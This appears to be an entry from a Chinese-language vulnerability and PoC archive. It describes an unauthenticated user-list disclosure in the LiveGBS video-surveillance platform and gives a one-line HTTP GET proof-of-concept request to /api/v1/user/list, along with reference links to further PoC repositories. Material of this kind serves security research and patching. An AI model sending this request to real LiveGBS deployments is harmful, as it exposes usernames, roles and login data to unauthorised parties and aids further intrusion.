---
title: LiveGBS /api/v1/user/list 信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄露
vendor: ''
product: LiveGBS
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/W7uBvI4o_rYoca3HzQIUvCnYjflwkicZr7wq7vbFD0REs6in31sZJZzIBVNBhXjcWNNlTJZY8gtVUb4WdInIC_cPF2foSR4
references:
- https://www.ddpoc.com/DVB-2023-4038.html
- https://cn-sec.com/archives/3094016.html
- https://cn-sec.com/archives/2714974.html
- https://www.cnblogs.com/Domren/articles/19068604
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/LiveGBS/LiveGBS%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E9%87%8D%E7%BD%AE%E6%BC%8F%E6%B4%9E.md
- https://github.com/admin772/POC/blob/main/LiveGBS/LiveGBS%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E9%87%8D%E7%BD%AE%E6%BC%8F%E6%B4%9E.md
---

# LiveGBS /api/v1/user/list 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/W7uBvI4o_rYoca3HzQIUvCnYjflwkicZr7wq7vbFD0REs6in31sZJZzIBVNBhXjcWNNlTJZY8gtVUb4WdInIC_cPF2foSR4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄露
- **影响产品**：LiveGBS
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

LiveGBS是一款由国标GB28181协议视频监控平台，提供视频监控设备接入、管理、播放、录像、级联等核心功能，广泛应用于安防监控、智慧城市、交通管理、公安执法等场景。该系统支持GB28181、RTSP、RTMP、FLV、HLS等多种流媒体协议，提供Web管理平台和移动端应用。LiveGBS的 /api/v1/user/list 接口存在权限校验缺失漏洞，未授权攻击者可直接访问该接口获取系统所有用户列表信息，包括用户名、角色、权限、创建时间、最后登录时间等敏感信息，导致严重的信息泄露风险。

## PoC

```http
GET /api/v1/user/list?q=&start=0&limit=100&enable=&sort=CreatedAt&order=desc HTTP/1.1
```

独立文件：[`pocs/2026/2026_livegbs-api-v1-user-list-信息泄露漏洞.http`](../../pocs/2026/2026_livegbs-api-v1-user-list-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.ddpoc.com/DVB-2023-4038.html
- https://cn-sec.com/archives/3094016.html
- https://cn-sec.com/archives/2714974.html
- https://www.cnblogs.com/Domren/articles/19068604
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/LiveGBS/LiveGBS%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E9%87%8D%E7%BD%AE%E6%BC%8F%E6%B4%9E.md
- https://github.com/admin772/POC/blob/main/LiveGBS/LiveGBS%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E9%87%8D%E7%BD%AE%E6%BC%8F%E6%B4%9E.md
